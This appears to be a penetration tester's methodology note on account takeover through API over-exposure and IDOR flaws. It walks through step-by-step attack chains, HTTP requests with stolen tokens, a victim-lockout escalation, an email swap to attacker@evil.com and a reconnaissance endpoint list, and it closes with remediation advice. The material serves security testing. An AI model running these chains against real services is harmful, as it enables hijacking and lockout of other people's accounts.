# API Data Over-Exposure Leading to Account Takeover

## Overview

API returns full DB documents exposing password hashes, verification tokens, reset tokens. Combined w/ cross-account features (team invitations), over-exposed fields on one user become exploitable against others.

---

## Pattern 1: Full Document Serialization — Missing DTO Layer

### Root Cause

No DTO/serialization filter → entire DB document returned. Includes bcrypt hashes, verification tokens, reset tokens.

### Discovery

```http
GET /api/user HTTP/1.1
Host: app.target.example.com
Authorization: Bearer <your_token>
```

Response includes sensitive fields not displayed in UI:

```json
{
  "user": {
    "_id": "UUID",
    "email": "test@email.invalid",
    "emailVerificationToken": "t3gauljva4dbu8zyn1xp6u",
    "password": "$2a$10$HsQX/kYcnyly.oaykq5RxuC/IOrpSOVQnaPM18.NNxfkU/AFYaTzG",
    "signupDate": "2018-07-11T20:39:31.070Z"
  }
}
```

Fields to look for:
- `emailVerificationToken` / `email_verification_token`
- `passwordResetToken` / `reset_token` / `resetPasswordToken`
- `password` (bcrypt/argon2 hash — enables offline cracking)
- Any `token`, `secret`, or `key` on user object
- `role`, `permissions`, `isAdmin`, `internalId`

### Detection

1. Create account, call all user-related API endpoints
2. Inspect full JSON response — look for internal fields not in UI
3. Trigger password reset for own account; re-call user API for dynamically-added token fields
4. If team/workspace feature exists, check if member data includes sensitive fields

---

## Pattern 2: Cross-Account Token Leak via Team Invitation

Team invitations require no confirmation. Once target added to attacker's team, team endpoint returns all members' full documents including `passwordResetToken`.

### Full Attack Chain

**Step 1:** Trigger password reset for target (public forgot-password — no auth required).
**Step 2:** Create team under attacker's account.
**Step 3:** Invite target by email. No confirmation — immediately added as member.
**Step 4:** Call team data endpoint:
```json
{
  "teamInfo": {
    "members": [
      {
        "_id": "TARGET_UUID",
        "email": "victim@example.com",
        "passwordResetToken": "abc123resettoken"
      }
    ]
  }
}
```
**Step 5:** Craft reset URL: `https://app.target.example.com/verify/<passwordResetToken>`
**Step 6:** Set new password, authenticate as victim.

### Optional Escalation — Lock Out Victim

1. Change compromised account's email to attacker-controlled address
2. Call `/api/user` — response contains new `emailVerificationToken`
3. Verify new email: `https://app.target.example.com/verify/<emailVerificationToken>`
4. Original owner cannot recover account via email

---

## Pattern 3: Registration IDOR Leaking Auth Token + Client-Side Password Confirmation Bypass

Email-existence check returns existing account's `auth_token` and `contact_id` in JSON redirect URL.

### Steps

**Step 1:** Intercept email-availability check during registration.
**Step 2:** Replace email with known victim email.
**Step 3:** Extract `auth_token` and `contact_id` from `redirect_url` field:
```json
{
  "redirect_url": "https://target.example.com/?auth_token=STOLEN_TOKEN&contact_id=12345&expire=1700000000"
}
```
**Step 4:** Open auth URL in incognito to authenticate as victim.
**Step 5:** Profile modification via direct API call (UI requires password confirmation; API does not):
```http
POST /api/account/update HTTP/1.1
Host: target.example.com
Authorization: Bearer STOLEN_TOKEN

{"email": "attacker@evil.com", "password": "newpassword"}
```
---
## Reconnaissance Checklist
```bash
GET /api/user
GET /api/me
GET /api/profile
GET /api/account
GET /api/settings
GET /api/team
GET /api/workspace/members

# After triggering reset for own account:
GET /api/user  # look for passwordResetToken field

# Team/org member data:
GET /api/team/members
GET /api/org/members

# Registration flows — check email-existence endpoints:
POST /api/auth/check-email
POST /api/register/validate
POST /candidate/create
```

---

## Notes

- Patterns 1 and 2: returning entire database document with no DTO common in early-stage apps using MongoDB with direct document serialization
- bcrypt hash alone = significant finding: enables offline brute-force with no server-side rate limiting
- Team invitation requiring no confirmation = critical enabler for cross-account exploitation
- Registration-flow IDOR often overlooked — endpoint's primary function (email existence check) appears benign
- Sensitive action broken access control frequently enforced only in UI layer — direct API calls bypass entirely

---

## Pattern 4: IDOR on Secondary Email → ATO

IDOR allows attacker to modify another user's secondary email. Secondary email accepted as login credential.

1. Identify profile update endpoint accepting secondary email param
2. Test ownership enforcement — change `user_id` to another user's ID
3. If update accepted, set secondary email to attacker-controlled address
4. Log in using secondary email as credential

**Triage note:** Secondary email fields frequently overlooked. Always test whether secondary email used as primary login credential, receives password reset tokens, or surfaces in SSO identity matching.

---

## Pattern 5: Self-Service Portal IDOR

Self-service portals (telecom, utility, SaaS) authenticating via phone/account number but accepting identifier as client-supplied param.

```
Step 1: Authenticate as account A (own phone/account)
Step 2: Capture account lookup/profile request in Caido
Step 3: Identify account identifier param (phone, subscriber ID)
Step 4: Replace with victim's identifier
Step 5: If response returns victim's data → IDOR confirmed
Step 6: Test write operations: OTP trigger, PIN reset, address change
Step 7: Test session token reuse across accounts
```

Telecom portals high-value: OTP-only auth with no secondary factor; recovery via knowledge-based answers; PII exposed; SIM swap/number porting operations → downstream attacks (SIM swap → 2FA bypass on banking apps).

---

## Remediation

- Apply DTO pattern — only serialize fields explicitly intended for frontend
- Never include password hashes, verification tokens, or reset tokens in API responses
- Require explicit acceptance for team invitations before granting membership and before including in team data responses
- Enforce password confirmation server-side on sensitive changes — never client-side only
- Validate registration-flow endpoints never expose credentials belonging to other accounts
